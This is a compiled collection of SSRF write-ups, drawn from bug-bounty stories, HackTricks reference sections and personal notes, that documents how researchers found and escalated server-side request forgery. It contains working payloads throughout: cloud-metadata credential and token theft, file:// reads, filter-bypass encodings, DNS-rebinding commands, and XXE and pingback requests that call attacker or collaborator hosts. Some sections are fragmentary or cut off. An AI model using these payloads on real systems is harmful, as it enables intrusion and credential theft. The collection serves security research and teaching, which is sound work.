# SSRF — Techniques

48 step-by-step write-ups.

## Bypassing URL Validation with IPv6: An SSRF Story

**Target:** unnamed SaaS collaboration platform (authenticated webhook API)

1. Identified the authenticated webhook creation endpoint POST /api/v1/webhooks?teamId=<teamId> taking a url body parameter with a public-URL-only policy.
2. Sent {"url":"http://127.0.0.1:80/","events":["project.created"]} and got 400 with {"error":{"code":"validation_error","message":"Webhook URL should be a public URL."}}.
3. Repeated with 169.254.169.254, localhost, and decimal/hexadecimal/octal IPv4 encodings - all rejected.
4. Sent {"url":"http://[::1]:80/","events":["project.created"]} and got 200 OK with a webhook secret token returned.
5. Tested [::ffff:127.0.0.1], [::ffff:169.254.169.254] and [64:ff9b::7f00:1] - all accepted, showing the validator never normalised IPv6.
6. Configured a webhook pointing at an external callback domain, then triggered POST /api/v9/projects?teamId=<teamId> with {"name":"ssrf-confirm-new-collab","framework":"nextjs"} to fire project.created; the callback server recorded DNS lookups and HTTP requests from the platform's own infrastructure.
7. Attempted to retrieve internal responses through delivery logs and response bodies, but the platform exposed no delivery status, so internal data exfiltration was not demonstrated.

Root cause: webhook URL validation only parsed and blocked IPv4 addresses, so IPv6 loopback, IPv4-mapped and NAT64 representations passed the public-URL check.

> Source: https://medium.com/@muhammedmoslaam/bypassing-url-validation-with-ipv6-an-ssrf-story-9e5998c5d4af

---

## The Bouncer Who Only Read IPv4: SSRF in WordPress Playground's CORS Proxy

**Target:** WordPress Playground CORS proxy (playground.wordpress.net ecosystem)

**Severity/Bounty:** Medium, $0 (duplicate)

1. Read url_validate_and_resolve() in the open-source proxy and found gethostbynamel() (IPv4 A records only) plus a CURLOPT_RESOLVE pin that only covers ports 80 and 443.
2. Baseline request GET /?http://127.0.0.1:8080/ returned 400 "Private IPs are forbidden", confirming the validator works on IPv4 literals.
3. Second baseline GET /?http://1.1.1.1:3306/probe returned 500 "Failed to connect to 1.1.1.1:3306", showing the pin covers internal ports on public IPv4.
4. Registered a free DuckDNS hostname with A = 1.1.1.1 and AAAA = ::1 so the IPv4 check passes while curl dials IPv6 loopback.
5. Requested GET /?http://<redacted>.duckdns.org:3306/probe and got 500 "curl_exec error: Received HTTP/0.9 when not allowed" - a connection to a non-HTTP service on the proxy's own [::1]:3306.
6. Probed port 11211 the same way; connection established then silently closed, confirming a second internal service was reachable.
7. Mapped port states through the error messages: AAAA=::1 with port 49999 gave "Failed to connect after 1003 ms" (closed), while AAAA=::ffff:192.0.2.1 dialled the chosen IPv4, turning the proxy into an internal port scanner.

Root cause: SSRF validation resolved only A records and the anti-rebinding IP pin was applied to ports 80/443 only, so a dual-stack hostname let curl reach internal IPv6 destinations.

> Source: https://medium.com/@Burrit00/the-bouncer-who-only-read-ipv4-ssrf-in-wordpress-playgrounds-cors-proxy-bcfeac7b37d3

---

## How I Got Paid for Turning an Image Fetcher into an Arbitrary File Read

**Target:** Anonymized web application (UAT environment, real bug bounty)

1. Find POST /api/v1/image-base-64 endpoint accepting an image URL parameter.
2. Confirm SSRF: replace image URL with http://httpbin.org/ip — Base64-decoded response returns the server's egress IP.
3. Switch scheme to file://: supply image=file:///etc/hostname — server reads and returns local file contents as Base64.
4. Escalate to sensitive files: /etc/passwd, application config files, environment variables.
5. Bypass any path filter by testing variations if initial file:// is blocked.
Root cause: Server-side HTTP client accepted the file:// scheme without scheme validation, turning a server-side fetch into an arbitrary local file read.

> Source: https://medium.com/@raahil.mw/how-i-got-paid-for-turning-an-image-fetcher-into-an-arbitrary-file-read-0d15679bae00

---

## Gitea Guarded Three Doors and Forgot the Fourth (CVE-2026-89430)

**Target:** Gitea (self-hosted Git server) — CVE-2026-89430, fixed in Gitea 28.0.0

**Severity/Bounty:** High (CVE)

1. Create a push mirror via POST /api/v1/repos/{owner}/{repo}/push_mirrors with remote_address pointing to a normal public hostname — passes the block list check at creation time.
2. After mirror is created, repoint the hostname's DNS to an internal IP address.
3. Trigger a sync (via timer or commit) — Gitea performs its own DNS lookup and connects to the now-internal address, bypassing the block list entirely.
4. Any authenticated user can do this since adding a push mirror only requires repo-admin rights (every user is admin of their own repos).
5. On each sync, Gitea pushes with --mirror --force, potentially overwriting internal git service repositories if they accept unauthenticated pushes.
Root cause: Host block list enforcement was only applied at mirror creation time; subsequent sync operations performed fresh DNS resolution without re-checking the policy. Pull mirrors re-check on every sync; push mirrors did not.

> Source: https://mayssare.medium.com/gitea-guarded-three-doors-and-forgot-the-fourth-e44d6e76e5e6

---

## DNS Rebinding + TLS Session ID/Session ticket

**Target:** N/A (reference: HACKTRICKS)

Requirements:

- **SSRF**
- **Outbound TLS sessions**
- **Stuff on local ports**

Attack:

1. Ask the user/bot **access** a **domain** controlled by the **attacker**
2. The **TTL** of the **DNS** is **0** sec (so the victim will check the IP of the domain again soon)
3. A **TLS connection** is created between the victim and the domain of the attacker. The attacker introduces the **payload inside** the **Session ID or Session Ticket**.
4. The **domain** will start an **infinite loop** of redirects against **himself**. The goal of this is to make the user/bot access the domain until it perform **again** a **DNS request** of the domain.
5. In the DNS request a **private IP** address is given **now** (127.0.0.1 for example)
6. The user/bot will try to **reestablish the TLS connection** and in order to do so it will **send** the **Session** ID/Ticket ID (where the **payload** of the attacker was contained). So congratulations you managed to ask the **user/bot attack himself**.

Note that during this attack, if you want to attack localhost:11211 (_memcache_) you need to make the victim establish the initial connection with www.attacker.com:11211 (the **port must always be the same**).\
To **perform this attack you can use the tool**: [https://github.com/jmdx/TLS-poison/](https://github.com/jmdx/TLS-poison/)\
For **more information** take a look to the talk where this attack is explained: [https://www.youtube.com/watch?v=qGpAJxfADjo\&ab_channel=DEFCONConference](https://www.youtube.com/watch?v=qGpAJxfADjo&ab_channel=DEFCONConference)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Testing notes

**Target:** N/A (reference: HACKTRICKS)

1. Enumerate whether the target parser accepts **scheme prefixes**, **redirection / outfile clauses**, **selectors**, **filters**, or **format-conversion suffixes**.
2. Probe for **CR/LF injection** inside filename-derived network requests when metadata endpoints require special headers.
3. Look for backends that support **write/create** operations, not only read/open. A legacy or obscure protocol handler may be the exfiltration path.
4. If the sink expects a specific container format, try built-in **raw import / conversion** features to wrap arbitrary bytes into an accepted object before exfiltration.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Protocols

**Target:** N/A (reference: HACKTRICKS)

- **file://**
  - The URL scheme `file://` is referenced, pointing directly to `/etc/passwd`: `file:///etc/passwd`
- **dict://**
  - The DICT URL scheme is described as being utilized for accessing definitions or word lists via the DICT protocol. An example given illustrates a constructed URL targeting a specific word, database, and entry number, as well as an instance of a PHP script being potentially misused to connect to a DICT server using attacker-provided credentials: `dict://<generic_user>;<auth>@<generic_host>:<port>/d:<word>:<database>:<n>`
- **SFTP://**
  - Identified as a protocol for secure file transfer over secure shell, an example is provided showcasing how a PHP script could be exploited to connect to a malicious SFTP server: `url=sftp://generic.com:11111/`
- **TFTP://**
  - Trivial File Transfer Protocol, operating over UDP, is mentioned with an example of a PHP script designed to send a request to a TFTP server. A TFTP request is made to 'generic.com' on port '12346' for the file 'TESTUDPPACKET': `ssrf.php?url=tftp://generic.com:12346/TESTUDPPACKET`
- **LDAP://**
  - This segment covers the Lightweight Directory Access Protocol, emphasizing its use for managing and accessing distributed directory information services over IP networks.Interact with an LDAP server on localhost: `'%0astats%0aquit' via ssrf.php?url=ldap://localhost:11211/%0astats%0aquit.`
- **SMTP**
  - A method is described for exploiting SSRF vulnerabilities to interact with SMTP services on localhost, including steps to reveal internal domain names and further investigative actions based on that information.

```
From https://twitter.com/har1sec/status/1182255952055164929
1. connect with SSRF on smtp localhost:25
2. from the first line get the internal domain name 220[ http://blabla.internaldomain.com ](https://t.co/Ad49NBb7xy)ESMTP Sendmail
3. search[ http://internaldomain.com ](https://t.co/K0mHR0SPVH)on github, find subdomains
4. connect
```

- **Curl URL globbing - WAF bypass**
  - If the SSRF is executed by **curl**, curl has a feature called [**URL globbing**](https://everything.curl.dev/cmdline/urls/globbing.html) that can help bypass WAFs. This [writeup](https://blog.arkark.dev/2022/11/18/seccon-en/#web-easylfi) demonstrates it in a **path traversal through the `file` protocol**:

```
file:///app/public/{.}./{.}./{app/public/hello.html,flag.txt}
```

- **Gopher://**
  - The Gopher protocol's capability to specify IP, port, and bytes for server communication is discussed, alongside tools like Gopherus and remote-method-guesser for crafting payloads. Two distinct uses are illustrated:
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## AI/OCR/media pipelines: verify **who** really fetches the URL

**Target:** N/A (reference: HACKTRICKS)

A URL parameter that eventually influences OCR or image generation is **not automatically a useful SSRF against the target environment**. First map the fetch origin:

- **target backend fetches it directly** --> real SSRF against that environment
- **third-party service fetches it** (OCR provider, cloud Vision API, external crawler) --> the request originates from that provider, so you usually **can't reach the target's localhost, RFC1918 space, or metadata endpoints**
- **browser fetches it** --> this is not SSRF

Quick triage workflow:

1. Send the URL to **Burp Collaborator / OAST** to confirm an outbound request exists.
2. Compare the **source IP / ASN** of the callback with the target's infra.
3. Read the code or trace the worker path to see whether the URL is handed to a third party or fetched by the application's own HTTP client.
4. Treat provider-side fetching as a different issue class unless that provider can still reach something interesting for the engagement.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Turning blind SSRF into readable output through downstream processors

**Target:** N/A (reference: HACKTRICKS)

If the server fetches the URL but does **not** return the body, inspect every field that controls how the fetched bytes are handled afterwards:

- `mime_type`, `content_type`, `file_type`, `parser`, `mode`, `format`
- prompt / attachment metadata sent to an OCR, LLM, preview, or image-generation pipeline
- template flags that switch between **image**, **text**, **markdown**, **HTML**, or **OCR** modes

A common upgrade path is:

1. confirm **blind SSRF** with OAST
2. point the URL to a harmless text endpoint such as `https://icanhazip.com`
3. force the downstream processor to treat the response as **text** (for example `mime_type=text/plain`)
4. look for the fetched response rendered inside the final artifact (generated image, OCR text, preview, moderation output, LLM response, PDF, etc.)

This turns a blind callback into **response exfiltration** without ever receiving the raw HTTP body directly. In modern AI features, the vulnerable pattern is often: **fetch attacker URL -> base64/attach response -> send it to the model together with attacker-controlled type metadata -> render model output back to the user**.

Useful proof targets once you suspect this pattern:

```text
https://icanhazip.com
http://127.0.0.1:6060/debug/pprof/cmdline
http://127.0.0.1:6060/debug/pprof/goroutine?debug=1
http://169.254.169.254/latest/meta-data/
http://169.254.170.2/v2/metadata
```

If you can only see error strings, they still help a lot: DNS failures, TLS validation errors, `401` from metadata services, and scheme-parsing errors often prove that the **backend** made the request and reached internal-only destinations.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Practical workflow

**Target:** N/A (reference: HACKTRICKS)

1. **Confirm OAST** using Interactsh / Burp Collaborator / webhook.site.
2. **Identify the fetch origin**: target backend, browser, or third-party provider. This decides whether you really have SSRF against the assessed environment.
3. **Derive internal hostnames** from DNS data, certificates, ELB names, app error messages, or naming conventions such as `jira`, `jenkins`, `grafana`, `solr`, `consul`, `redis`, `gitlab`, `argo`, `vault`, `kibana`.
4. **Spray platform-specific canaries** instead of only probing `/` on random ports.
5. If the sink is blind, fuzz **downstream interpretation fields** (`mime_type`, parser/format flags, OCR or LLM attachment metadata) to try to convert it into a readable exfiltration channel.
6. If you get any sign of internal reachability, pivot into:
   - [cloud-ssrf.md](cloud-ssrf.md) for metadata endpoints
   - [url-format-bypass.md](url-format-bypass.md) for allowlist bypasses
   - protocol-specific exploitation from the main [SSRF page](README.md)

A blind SSRF with only **DNS callbacks** can still be enough to:

- prove access to **specific internal applications**
- prove access to **cloud metadata**
- turn a "low severity webhook issue" into a **credential theft** or **internal admin plane** finding
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## DNS rebinding bypass (2025+)

**Target:** N/A (reference: HACKTRICKS)

Even when an SSRF filter performs a **single DNS resolution before sending the HTTP request**, you can still reach internal hosts by rebinding the domain between lookup and connection:

1. Point `victim.example.com` to a public IP so it passes the allow‑list / CIDR check.
2. Serve a very low TTL (or use an authoritative server you control) and rebind the domain to `127.0.0.1` or `169.254.169.254` just before the real request is made.
3. Tools like **Singularity** (`nccgroup/singularity`) automate the authoritative DNS + HTTP server and include ready‑made payloads. Example launch: `python3 singularity.py --lhost <your_ip> --rhost 127.0.0.1 --domain rebinder.test --http-port 8080`.

This technique was used in 2025 to bypass the BentoML "safe URL" patch and similar single‑resolve SSRF filters.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Ssrf

**Target:** N/A (reference: NOTES)

th |
| tomcat | Bruteforce attack against Tomcat Manager |
| custom | Send custom data to a listening service, e.g: netcat |
| memcache | Store data inside the memcache instance |

-- http://localhost

reports
blind-ssrf-allows-internal-ports-scanning
1. Open this url in browser. ( https://example.com/support/tickets/new )
2. Fill the submit request form and put your burpsuite collaborator URL in subject field and fill the rest form with test data and click submit.
3. Now check your burpsuite collaborator and you will see that DNS and HTTP request hit in collaborator, and this is a SSRF vulnerability
4. Now to scan port, again fill a new submit request form and this time use your burpsuite collaborator URL with port like this xdec54tyfdfgl7s95ujvg8c2skmyd44svnjc.oastify.com:25
5. If port is open the you will get request from specific request like for port 25 and 80 you got SMTP and HTTP queries in collaborator respectively, and if port is closed then only DNS query hit in burpsuite collaborator.	
SSRF To Internal Data Access Via PDF Print Feature
https://bishal0x01.medium.com/ssrf-to-internal-data-access-via-pdf-print-feature-b8e6a912844a
SSRF Bypass by DNS Rebinding
https://www.youtube.com/watch?v=DUwH2fuobaw
SSRF bypass using DNS rebinding by leet cipher
https://www.youtube.com/watch?v=90AdmqqPo1Y
SSRF Exploitation via DNS Rebinding with Just 1 in 30 Successful Requests
https://mokhansec.medium.com/bypassing-filters-ssrf-exploitation-via-dns-rebinding-with-just-1-in-30-successful-requests-2fdc3a9cfd7d
Html to Pdf converter ssrf
https://bughunter25.medium.com/a-tale-of-html-to-pdf-converter-ssrf-and-various-bypasses-4a3e11030c77
https://hackerone.com/reports/781295
-- When testing for SSRF using a black list, take internal IP addresses and when encoding them, dont encode entire IP. Encode 1 octet of the IP address, or 2 or 3. For Instance: AWS Metadata - 0251.254.169.254
Unauthenticated SSRF Leading To Interal Port Scanning
1. intercept some request and send it to repeater
2. replace link in GET consumerUri param with collab link and check HTTP internal IP
3. replace collab link in the GET param with the IP:80 and IP:22 and so on
4. This is the way we are scanning internal ports, and it shows admin dashboard on IP:8081
DNS Rebinding attack
https://medium.com/@wanderervoid9/dns-rebinding-attack-3293d4efa38c
Blind SSRF in facebook
https://amineaboud.medium.com/10000-facebook-ssrf-bug-bounty-402bd21e58e5
SSRF by chaining from my registered doman
https://darkt.medium.com/how-i-found-tricky-server-side-request-forgery-ssrf-96c5fb630acd
Root cause: N/A (reference technique, no target context)

---

## Collab/SSRF/pingback alternative:

**Target:** N/A (reference: NOTES)

interactsh.com
ceye.io
requestcatcher.com
canarytokens.org
webhook.site
ngrok.com
pingb.in
swin.es
requestbin.net
ssrftest.com
rbnd.gl0.eu
dnslog.cn
beeceptor.com
https://github.com/Leoid/AWSBurpCollaborator ## Run private collaborator instance in AWS
https://github.com/yeswehack/pwn-machine ## Run your own collab server

SSRF WITH XLSX FILE UPLOAD:

1. $ unzip ../poc.xlsx # any xlsx file can be used here
This is how your `xl/workbook.xml` should now appear.
<xml...>
<!DOCTYPE x [ <!ENTITY xxe SYSTEM "http://yourinstance.burpcollaborator.net/"> ]>
<x>&xxe;</x>
<workbook...>
You can also add it in `xl/sharedStrings.xml`.
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE foo [ <!ELEMENT t ANY > <!ENTITY xxe SYSTEM "http://yourinstance.burpcollaborator.net/"> ]>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="10" uniqueCount="10"><si><t>&xxe;</t></si><si><t>testA2</t></si><si><t>testA3</t></si><si><t>testA4</t></si><si><t>testA5</t></si><si><t>testB1</t></si><si><t>testB2</t></si><si><t>testB3</t></si><si><t>testB4</t></si><si><t>testB5</t></si></sst>
2. $ zip -r ../poc.xlsx
3. Add this `poc.xlsx` file to your application now.
4. Check your Burp Collaborator client now to see whether any hits were received.
Root cause: N/A (reference technique, no target context)

---

## SSRF — Basic and Blind

**Target:** N/A (reference: personal security KB)

1. Find parameters that accept URLs: webhooks, PDF generators, import functions, integrations
2. Replace URL with Burp Collaborator / interactsh link
3. Check Collaborator — HTTP hit = vulnerable, DNS only = less exploitable
4. Escalate to internal: localhost, 127.0.0.1, 169.254.169.254
5. Try all URL schemes: http, https, file, ftp, gopher, ldap, dict
6. Bypass filters: octal encoding, IPv6, 0.0.0.0, DNS rebinding
7. Try open redirect chaining to bypass allowlists
8. Port scan internal services via response time differences
9. Blind SSRF: use timing + error-message oracle to map routable ranges and live ports (see timing_error_oracle)
10. 9b. Pivot the service mesh: 127.0.0.1:15000 Envoy admin → /config_dump /clusters /certs; decode x-envoy-peer-metadata; NEVER /quitquitquit or /drain_listeners
11. 9c. Probe Vault :8200 unauth sys endpoints; enumerate K8s auth roles via the login error oracle (see vault_8200)
12. 9d. Escalate reach → exploit with gopher:// when schemes allow (Redis cron, FastCGI RCE)
13. 9e. Cloud creds chain: IMDSv1 paths, IMDSv2 PUT-token bypass, K8s /healthz + TLS SAN leak

Root cause: N/A (reference technique, no target context)

---

## Detection / Recon

**Target:** N/A (reference: personal KB)

1. Look for parameters that accept URLs: `url=`, `endpoint=`, `path=`, `src=`, `image=`, `fetch=`, `redirect=`
2. Check Referer header logging (analytics pipelines may fetch Referer URLs)
3. Capture SSRF with Burp Collaborator, interactsh, or webhook.site
4. Look for response body differences or timing differences

Root cause: N/A (reference technique, no target context)

---

## Methodology

**Target:** N/A (reference: personal KB)

1. Identify URL-consuming parameters and headers (Referer)
2. Send a callback to Burp Collaborator / interactsh to confirm SSRF
3. Probe internal services: `127.0.0.1:22`, `:80`, `:8080`, `:8443`, `:6379` (Redis)
4. Fetch cloud metadata endpoint for credentials
5. If filtered, apply IP encoding / DNS rebinding / redirect bypass
6. Escalate with gopher:// to interact with TCP services (Redis, SMTP)
7. Try file:// for local file read

Root cause: N/A (reference technique, no target context)

---

## Blind SSRF via WordPress xmlrpc.php pingback.ping

**Target:** WordPress subdomain in a private bug bounty program

1. Recon with subfinder/findomain/Google dorking; find a WordPress subdomain.
2. Directory-fuzz and confirm xmlrpc.php is reachable without authentication.
3. POST /xmlrpc.php with Content-Type: application/xml and <?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall> to list methods - pingback.ping is available.
4. POST /xmlrpc.php with <methodName>pingback.ping</methodName> and params <string>http://attacker.com/log</string> (source) and <string>http://internal-server.local/</string> (target).
5. Watch the attacker listener for the callback and use timing/response to map internal hosts and ports.
Root cause: xmlrpc.php was left enabled and unauthenticated, and pingback.ping fetches an attacker-supplied URL server-side without validating the destination.

> Source: https://medium.com/@guravtushar231/blind-ssrf-vulnerability-97d2f1decfe6

---

## Blind SSRF in a Contact-Form Subject Field Enables Internal Port Scanning

**Target:** large wide-scope program

1. Find a contact/query form; put a Burp Collaborator URL in every field (first name, last name, subject, description) and submit.
2. Multiple Collaborator hits confirm SSRF; narrow it by using per-field subdomains (`collab/name`, `collab/subject`, ...) — the `subject` field is the sink.
3. Because the request is POST-based, exfiltration is hard; instead use the SSRF for port scanning.
4. Point the subject at internal hosts/ports (`http://127.0.0.1:<port>`) and watch Collaborator DNS hits — closed ports produce DNS lookups that reveal liveness.
5. Map the internal services and report the blind SSRF with the port-scan evidence.
Root cause: The contact-form subject value was fetched server-side without validation, giving a blind SSRF that could be used to scan internal hosts and ports.

> Source: https://medium.com/h7w/server-side-request-forgery-ssrf-allows-internal-ports-scanning-ef7edf6534b7

---

## Blind SSRF via profile_picture_url Escalated to AWS Credentials and S3 Access

**Target:** redacted.com (bug bounty)

1. In the profile settings, connect Facebook and choose "Use Facebook Profile Picture"; intercept the multipart `POST /profile` request.
2. Note the `profile_picture_url` parameter — point it at a Burp Collaborator URL and confirm the server fetches it (blind SSRF).
3. Point it at the EC2 metadata service: `http://169.254.169.254/latest/dynamic/instance-identity/pkcs7` and `.../rsa2048` to confirm metadata reachability.
4. Retrieve IAM credentials from the metadata service, then export them: `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `AWS_SESSION_TOKEN`, `AWS_DEFAULT_REGION`.
5. Enumerate S3 with the credentials and escalate to further AWS access/RCE.
Root cause: The `profile_picture_url` parameter was fetched server-side without validation, giving a blind SSRF that reached the EC2 metadata service and leaked IAM credentials.

> Source: https://medium.com/@DrakenKun/how-i-turned-a-low-blind-ssrf-into-a-critical-vulnerability-with-strategic-impact-escalation-536505cc4352

---

## SSRF and LFI Through a Site-Audit Tool's URL Parameter ($900)

**Target:** Example.com Site Audit tool

**Severity/Bounty:** $900

1. Open the Site Audit feature (it fetches a URL you supply) and capture the request.
2. Point the URL at a Burp Collaborator host and confirm the server fetches it — SSRF.
3. Probe internal targets through the same parameter (localhost, RFC1918 hosts) to reach unintended systems.
4. The tool leaks file paths in error messages — pivot to LFI with traversal: `http://example.com/../../../../etc/passwd`.
5. Confirm file read and report the SSRF+LFI chain.
Root cause: The site-audit tool fetched arbitrary user-supplied URLs server-side without validation, and its error handling leaked filesystem paths, allowing SSRF into internal services and LFI via traversal.

> Source: https://myselfakash20.medium.com/the-900-bug-my-journey-through-ssrf-and-lfi-exploits-222feb276deb

---

## SSRF via a Print-to-PDF Feature Using Base64-Encoded HTML Payloads

**Target:** financial application (aa.REDACTED.com)

1. Find a feature that converts HTML to PDF: the client encodes the HTML in Base64 and posts it to `/REDACTED/Print/PrintToPDF`.
2. Replace the Base64 body with an HTML payload that references internal resources (AWS metadata, `file:///` paths, internal hosts).
3. The server renders your HTML and fetches the referenced URLs — SSRF.
4. Iterate payloads, re-encoding each in Base64, to reach internal services and read their responses in the generated PDF.
5. Extract sensitive internal data and report the SSRF.
Root cause: The PDF-print endpoint rendered attacker-supplied HTML server-side and fetched every referenced resource without validation, giving SSRF into internal services and the metadata endpoint.

> Source: https://bishal0x01.medium.com/ssrf-to-internal-data-access-via-pdf-print-feature-b8e6a912844a

---

## SSRF from an image/proxy URL parameter to AWS instance credentials

**Target:** Redacted web app on AWS

**Severity/Bounty:** Not stated

1. Find a server-side fetch of a user-supplied URL (avatar-from-URL, link preview, `?url=` proxy).
2. Point it at `http://169.254.169.254/latest/meta-data/` and confirm the response is relayed back.
3. Walk to `/latest/meta-data/iam/security-credentials/<role>` and read the temporary access key, secret and token.
4. Use the credentials to list and download the instance's S3 buckets.
Root cause: No allowlist/denylist or egress restriction is applied to server-side fetches, and IMDSv1 is reachable from the application.

> Source: https://infosecwriteups.com/ssrf-leads-to-access-aws-metadata-21952c220aeb

---

## Blind SSRF through an <img> tag rendered into a server-side PDF

**Target:** Redacted pentest target

**Severity/Bounty:** Not stated

1. Find a field rendered server-side into a generated PDF/HTML document (invoice, form, report).
2. Inject `<img src="http://169.254.169.254/latest/meta-data/">` into that field.
3. Generate the document; the renderer fetches the URL server-side, so the request originates from the target's network.
4. Confirm via your listener (or the metadata body reflected into the document) that the fetch happened - blind SSRF with cloud-metadata reach.
Root cause: The HTML-to-PDF renderer loads external resources from user-controlled markup with no egress restrictions.

> Source: https://medium.com/@imhunterand/blind-ssrf-due-to-img-tag-injection-in-page-form-3938c6ea032

---

## IDOR to SSRF to RCE through an S3 image-fetch endpoint

**Target:** Bug bounty target (visitor management SaaS)

**Severity/Bounty:** Not stated

1. Exploit an IDOR on `/visitors/?...&building_id=1266` to dump all visitor PII including photos.
2. While reading the records, notice the image fetch: `https://subs.example.io/s3File?url=https://s3-us-west-1.amazon.com/filename.jpeg`.
3. Replace the URL with `https://google.com/` - the server returns Google's index page (SSRF). Only the index page worked, so host your own server and confirm you control the fetch.
4. Pivot the SSRF into the internal network and escalate to RCE (the article's chain).
Root cause: The `url` parameter is fetched server-side without validation, and visitor records are exposed by IDOR - two independent authorization/validation failures that chain into internal access.

> Source: https://medium.com/@0x0Asif/how-i-found-my-first-rce-8f8033883dc4

---

## Wayback-recon SSRF: unvalidated apiEvent/accessUrl parameters reach internal hosts

**Target:** Bug bounty program (redacted webinar platform)

**Severity/Bounty:** Not stated

1. Run subfinder + httprobe, then `waybackurls` over the live hosts and `httpx -status-code -title` to filter live URLs.
2. Grep the URL list for keywords: `url=`, `redirect_url=`, `accessUrl=`, `accessToken`, `id=`, `payment`, `token`.
3. Found `/webinar/?roomId=...&accessToken=...&apiEvent=https://example.com/api/meet&accessUrl=https://example.com/api/accessCheck/`.
4. Replace `apiEvent` and `accessUrl` with a Burp Collaborator URL, load the page, and receive DNS + HTTP from the target's internal IP - confirmed SSRF.
5. Whois the source IP to prove it belongs to the target's organisation, then enumerate internal services.
Root cause: User-supplied `apiEvent`/`accessUrl` URLs are fetched server-side with no allowlist, exposing the internal network.

> Source: https://srahulceh.medium.com/bug-bounty-how-i-found-an-ssrf-reconnaissance-7b1821a1b1fd

---

## CVE-2021-40438: Apache mod_proxy SSRF to cloud metadata (real disclosure)

**Target:** eea.europa.eu (Apache HTTP Server <= 2.4.48)

**Severity/Bounty:** Not stated (disclosed)

1. Identify Apache httpd <= 2.4.48 with mod_proxy enabled.
2. Standard SSRF payloads fail; switch to the CVE-2021-40438 form: `https://target/?unix:<long padding>|http://169.254.169.254/latest/meta-data/`.
3. The `unix:` socket prefix plus `|` makes mod_proxy forward the request to the attacker-specified URL.
4. Read instance metadata (and internal services) through the proxy; disclose to the vendor.
Root cause: mod_proxy accepts a crafted `unix:` URL whose trailing `|http://...` is treated as the upstream target, letting an unauthenticated request become an arbitrary server-side request.

> Source: https://medium.com/@Parag_Bagul/ssrf-attack-leading-to-aws-metadata-e95155fa6c6f

---

## HTML injection in an invoice PDF to EC2 credentials via a decimal-encoded metadata IP

**Target:** Private bug bounty program (invoice generator)

**Severity/Bounty:** Not stated

1. The invoice address field is rendered into a server-side generated PDF; inject `<iframe src="http://169.254.169.254/latest/meta-data/">`.
2. The save is blocked: a blacklist matches the metadata IP.
3. Convert the IP to decimal (`169.254.169.254` -> `2852039166`) and submit `http://2852039166/latest/meta-data/`.
4. Generate and download the invoice - the metadata page is printed into the PDF.
5. Walk to `identity-credentials/ec2/security-credentials/ec2-instance` the same way to read the access key, secret and token.
Root cause: The PDF renderer fetches user-supplied resources server-side, and the blacklist matches the dotted-quad string rather than the resolved address.

> Source: https://medium.com/@Cybervenom/story-about-escalation-of-html-injection-to-ec2-instance-credentials-leak-e2cbd7343a83

---

## SSRF and LFI through a document-to-PDF upload feature

**Target:** Bug bounty program (redacted)

**Severity/Bounty:** Not stated

1. Upload a Word document; the backend converts it to PDF and returns the converted file - user-controlled content is processed server-side.
2. Embed an external resource in the document (image URL, linked object, external entity) pointing at a Burp Collaborator; the converter fetches it.
3. Swap the URL for `file:///etc/passwd` and for internal hosts - the backend's fetch reaches local files and internal services.
4. Confirm LFI by reading a known file, then report the SSRF + LFI chain.
Root cause: The server-side document converter resolves external references from user-supplied files without restricting schemes or destinations.

> Source: https://medium.com/@raymond-lind/ssrf-lfi-in-uploads-feature-a134aa467abf

---

## AWS SSRF to root via SSM on a trading platform (INR 175,000)

**Target:** Indian trading startup (redacted)

**Severity/Bounty:** INR 175,000

1. Crawl the app and look for URL-carrying parameters; the password-reset endpoint has `return_url`, and Burp's Collaborator flags an external service interaction on it.
2. Headers (`X-Amz-Cf-Id`) and S3 profile-photo fetches show the stack is AWS.
3. Point `return_url` at `http://169.254.169.254/latest/meta-data/` - the metadata is returned; walk to `iam/security-credentials/<role>` and read the keys plus session token.
4. Read `/latest/meta-data/placement/availability-zone` for the region, export the credentials and configure the AWS CLI.
5. The instance role permits SSM: `aws ssm send-command` runs commands on the instance, giving root on production.
Root cause: The `return_url` parameter is fetched server-side with no allowlist, and the instance profile carries SSM permissions, turning an SSRF into remote command execution.

> Source: https://logicbomb.medium.com/a-bug-worth-1-75lacs-aws-ssrf-to-rce-8d43d5fda899

---

## HTML injection escalated to SSRF for an instant Hall of Fame

**Target:** Bug bounty program (redacted)

**Severity/Bounty:** Hall of Fame

1. Find a reflected HTML injection: submit `<h1>test</h1>` in a parameter or profile field and confirm it renders unencoded.
2. Escalate the injection to a server-side fetch: `<img src="http://<your-listener>/x">` - if the server renders the page to PDF/screenshot/email preview, the backend requests your URL.
3. Point the `src` at a Burp Collaborator or your own listener, confirm the inbound HTTP interaction (source IP, User-Agent of the backend).
4. Move the target to internal addresses (`http://127.0.0.1:<port>/`, cloud metadata) to demonstrate SSRF impact.
5. Report the HTMLi-to-SSRF chain; HTML injection alone is low, the server-side fetch is what pays.
Root cause: The HTML injection is rendered by a server-side component (PDF/email/preview generator) that resolves external resources, so injected markup becomes a server-side request.

> Source: https://medium.com/@whitehatcyber404/how-to-find-escalating-html-to-ssrf-i-instantly-got-the-hof-within-5minutes-805f173c34e4

---

## SSRF through a `__host` parameter to Google Cloud metadata: leaked access token ($1,000)

**Target:** Private HackerOne program (redacted.com)

**Severity/Bounty:** USD 1,000

1. Recon with subdomain/live-host/wayback automation, then filter archived URLs with `gf ssrf` to find URL-carrying parameters.
2. A parameter `__host` fetches content from GitHub; put a Burp Collaborator URL in it and confirm the callback is reflected on screen.
3. Probe cloud metadata: `?__host=169.254.169.254&__proto=https` against `/latest/meta-data/iam/security-credentials/` - AWS returned 502.
4. Switch to the Google Cloud metadata endpoint: the response is `Missing required header: Metadata-Flavour`; add `Metadata-Flavor: Google`.
5. Fetch `GET /computeMetadata/v1/instance/service-accounts/default/token?__host=169.254.169.254&__proto=http` - the OAuth access token is returned; also pull scopes, service-account email, region and instance id.
6. Report with the token POC; paid $1,000.
Root cause: The `__host` parameter is fetched server-side with no destination allowlist, and the instance's metadata service is reachable, so the instance service-account token is exposed.

